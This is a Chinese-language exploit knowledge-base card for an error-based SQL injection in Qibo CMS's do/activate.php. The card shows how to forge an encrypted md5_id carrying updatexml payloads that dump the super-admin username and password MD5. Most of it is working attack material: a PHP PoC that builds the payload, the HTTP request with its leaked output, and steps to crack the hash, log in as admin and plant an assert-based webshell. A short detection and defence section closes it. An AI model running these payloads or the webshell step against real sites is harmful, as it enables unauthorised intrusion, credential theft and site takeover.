---
id: web-generic-sqli-qibo-cms-activate-md5-id-mymd5-username-updatexml
title: 齐博CMS do/activate.php 激活序列 SQL 注入：mymd5 解密出的 username 未过滤拼入 get_passport 的 username='$value'，updatexml 报错读超管用户名与 MD5 密码
type: scenario
domain: web
path: web/generic/sqli
technique: qibo-cms-activate-mymd5-username-error-based-sqli
tags:
- php
- cms
- qibo
- sql-injection
- error-based
- updatexml
- md5
- activate
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1420
  verified_at: '2026-12-20T11:27:18+08:00'
  notes: 已对照原文与全部19张图核对：activate.php 流程、get_passport 拼接、updatexml 报错回显与超管用户名/密码读取步骤一致；未实际请求目标；已删除原文未给出的版本猜测
url: /docs/web/generic/sqli/web-generic-sqli-qibo-cms-activate-md5-id-mymd5-username-updatexml/
draft: false
kb_aliases:
- 齐博CMS 激活 SQL 注入
- do/activate.php 注入
- md5_id 注入
- get_passport 注入
- 激活序列 SQL 注入
- username=$value 注入
---

## 一句话结论

齐博CMS 的 `do/activate.php?job=activate&md5_id=...` 先用 `mymd5($md5_id,'DE')` 解密激活序列得到 `$username` 与 `$password`，随后把 `$username` 传入 `get_allInfo($username,'name')` → `get_passport($value,'name')`，而 get_passport 直接拼接 `"username='$value'"` 执行 `SELECT * FROM qb_members WHERE ...`，全程没有过滤或转义；攻击者用已知的 mymd5 密钥在本地把 `aaa' and (updatexml(...))#'\taaaa` 加密成合法 md5_id，就能让解密出的 username 变成 SQL 片段，用 updatexml 报错回显读出超级管理员用户名（`qb_memberdata` 中 groupid=3）和 `qb_members` 里的密码 MD5，破解后登录管理后台。

## 原理

- **入口流程**（`do/activate.php`，`$job=='activate'` 分支）：

  ```php
  list($username,$password)=explode("\t",mymd5($md5_id,'DE'));
  $rs=$userDB->get_allInfo($username,'name');
  if($rs&&$rs[password]==$password){ /* UPDATE ... yz='1'; refreshto(...) */ }
  else { showerr("帐号激活失败!"); }
  ```

  `md5_id` 是 GET 参数，解密后按 `\t` 拆成用户名与密码（密码为库中存储的 MD5 值）。
- **注入点**（`inc/class.user.php` 的 `get_allInfo()` → `get_passport()`）：

  ```php
  function get_allInfo($value,$type='id'){
      $array1=$this->get_passport($value,$type);   // 先查通行证表
      if(!$array1){ return ; }
      /* ... 再 get_info() 合并 ... */
  }
  function get_passport($value,$type='id') {
      $sql = $type=='id' ? "uid='$value'" : "username='$value'";
      $rs = $this->db_passport->get_one("SELECT * FROM {$this->memberTable} WHERE $sql");
      return $rs;
  }
  ```

  `$type='name'` 走入 `username='$username'`，`$username` 来自 mymd5 解密结果，没有任何 addslashes/白名单/参数化，单引号可直接闭合。
- **为什么必须先伪造 md5_id**：mymd5 是带完整性校验的自定义加密（末尾 10 位 md5 码 + XOR 流 + 固定盐 + `QIBO|ADD` 占位），DE 阶段校验 `substr(md5(明文),8,10)` 不通过就返回 NULL，直接在 md5_id 里塞引号不会被解密出来。因此载荷要以 `username\tpassword` 形式在本地用站点 mymd5() 加密；密钥 `$webdb[mymd5]` 可由 `rands(10)` 的 `mt_srand((double)microtime()*1000000)` 六位种子 + passport cookie 已知明文爆破恢复（见关联卡），或对远程逐种子试探。
- **报错回显**：数据库报错直接拼进页面（`数据库连接出错:SELECT ...` + `XPATH syntax error: '...'` 1105），因此 `updatexml(1,concat(0x7e,<子查询>,0x7e),1)` 能把 32 字节以内的结果带出来；密码段随便填（如 `aaaa`）即可，`$rs[password]==$password` 校验不通过只会让页面随后显示“帐号激活失败!”，注入在查询阶段已经发生。
- **拿到管理员**：`qb_memberdata` 存 uid/groupid，`qb_group` 中 gid=3 为“超级管理员”；先 `select username from qb_memberdata where groupid=3` 得到超管用户名，再 `select password from qb_members where username='<超管>'` 得到口令 MD5，在线 MD5 库破解后登录后台（原文 admin666，MD5 前缀 8a30ec6807f71bc69d096d8e4d501ad 对应明文 admin666）。

## 触发条件

- 目标为齐博CMS（原文未标注具体版本），`do/activate.php` 可访问。
- 攻击者能在本地调用 mymd5() 构造 md5_id：已恢复 `$webdb[mymd5]`（种子爆破/配置泄露），或愿对 10^6 个种子逐个远程试探；也可直接使用站点的 mymd5() 实现。
- 数据库错误回显开启（页面返回“数据库连接出错: ... XPATH syntax error ...”）；否则需改盲注。
- 数据库账号可读 `qb_members`、`qb_memberdata`、`qb_group`。

## 利用步骤

1. 本地用已知密钥把注入载荷加密：`mymd5("aaa' and (updatexml(1,concat(0x7e,(substring((select username from qb_memberdata where groupid=3),1,32)),0x7e),1))#\taaaa")`，得到 md5_id（注意 `+` 传 URL 时要 `%2B`）。
2. 请求 `do/activate.php?job=activate&md5_id=<md5_id>`；页面报 `数据库连接出错:SELECT * FROM qb_members WHERE username='aaa' and (...) ... XPATH syntax error: '~admin666~' 1105`，读出超管用户名。
3. 同法读密码哈希：`and (updatexml(1,concat(0x7e,(substring((select password from qb_members where username='admin666'),1,32)),0x7e),1))#`，回显 MD5。
4. 到在线 MD5 库查明文（原文得 admin666），用超管账号登录管理后台。
5. 后台再找 getshell 点（如添加栏目名 `${assert($_POST[a])}` 写入 data/guide_fid.php，见关联卡），用菜刀/蚁剑连接。
6. 若报错被关闭：把 updatexml 换成布尔/时间盲注（`substring` 逐位判断），或换用本 CMS 的其他注入点。

## PoC

```php
<?php
// 本地构造 md5_id（需站点 mymd5() 与恢复出的 $webdb[mymd5]）
$webdb_mymd5 = '<恢复出的 10 位密钥>';
$user_part   = "aaa' and (updatexml(1,concat(0x7e,(substring((select username from qb_memberdata where groupid=3),1,32)),0x7e),1))#";
$md5_id      = str_replace('+', '%2B', mymd5_local($user_part . "\t" . "aaaa", 'EN', '', $webdb_mymd5));
echo "do/activate.php?job=activate&md5_id=" . $md5_id;
```

```text
GET /do/activate.php?job=activate&md5_id=<上面输出> HTTP/1.1
→ 数据库连接出错:SELECT * FROM qb_members WHERE username='aaa' and (updatexml(1,concat(0x7e,(substring((select username from qb_memberdata where groupid=3),1,32)),0x7e),1))#' XPATH syntax error: '~admin666~' 1105
```

## 变体与关联

- 变体：`extractvalue(1,concat(0x7e,<子查询>))` 或 floor/rand 双查询报错替代 updatexml；32 字节限制用 `substring(...,offset,32)` 分段。
- 变体：不恢复密钥、直接对远程枚举 10^6 个种子逐个试 md5_id（或以注册邮件里的 md5_id 做本地种子爆破）。
- 变体：若 `$type='id'` 路径也能到达（其它入口调 get_allInfo），注入点为 `uid='$value'`。
- 关联：[[crypto-prng-qibo-cms-mymd5-microtime-seed-brute-passport-cookie-key-recovery]]（恢复 `$webdb[mymd5]` 并伪造 md5_id）、[[web-php-rce-qibo-cms-admin-guide-fid-column-name-assert-interpolation]]（后台 getshell：栏目名写 data/guide_fid.php）、[[web-generic-sqli-qibo-cms-admin-html-sphtml-iddb-implode-in-updatexml]]（同 CMS 后台 make_SPhtml 的另一处 updatexml 报错注入）、[[web-php-rce-qibo-cms-variable-overwrite-eval-db-webshell]]（同 CMS 的另一 RCE）。
- 边界：表名/字段（qb_members、qb_memberdata、qb_group）取自原文环境，其他版本可能不同；密钥错误时 mymd5 DE 返回 NULL，只会看到“帐号激活失败!”；无报错回显时需盲注或换注入点。

## 检测与防御

- 检测：`do/activate.php` 的 md5_id 异常长或呈 base64+10 位 hex 样式；页面/日志出现 `XPATH syntax error`、`数据库连接出错:SELECT`；同一 IP 大量注册后紧跟激活请求。
- 防御：`get_passport()` 等所有 SQL 改为参数化预处理，或对 username 做 `^[a-zA-Z0-9_]+$` 白名单；关闭 `display_errors`；mymd5 密钥改用 `random_bytes()` 而非 microtime 种子；激活链接改为服务端一次性随机 token 并绑定用户/过期时间；不在 cookie 中输出 mymd5(口令)。
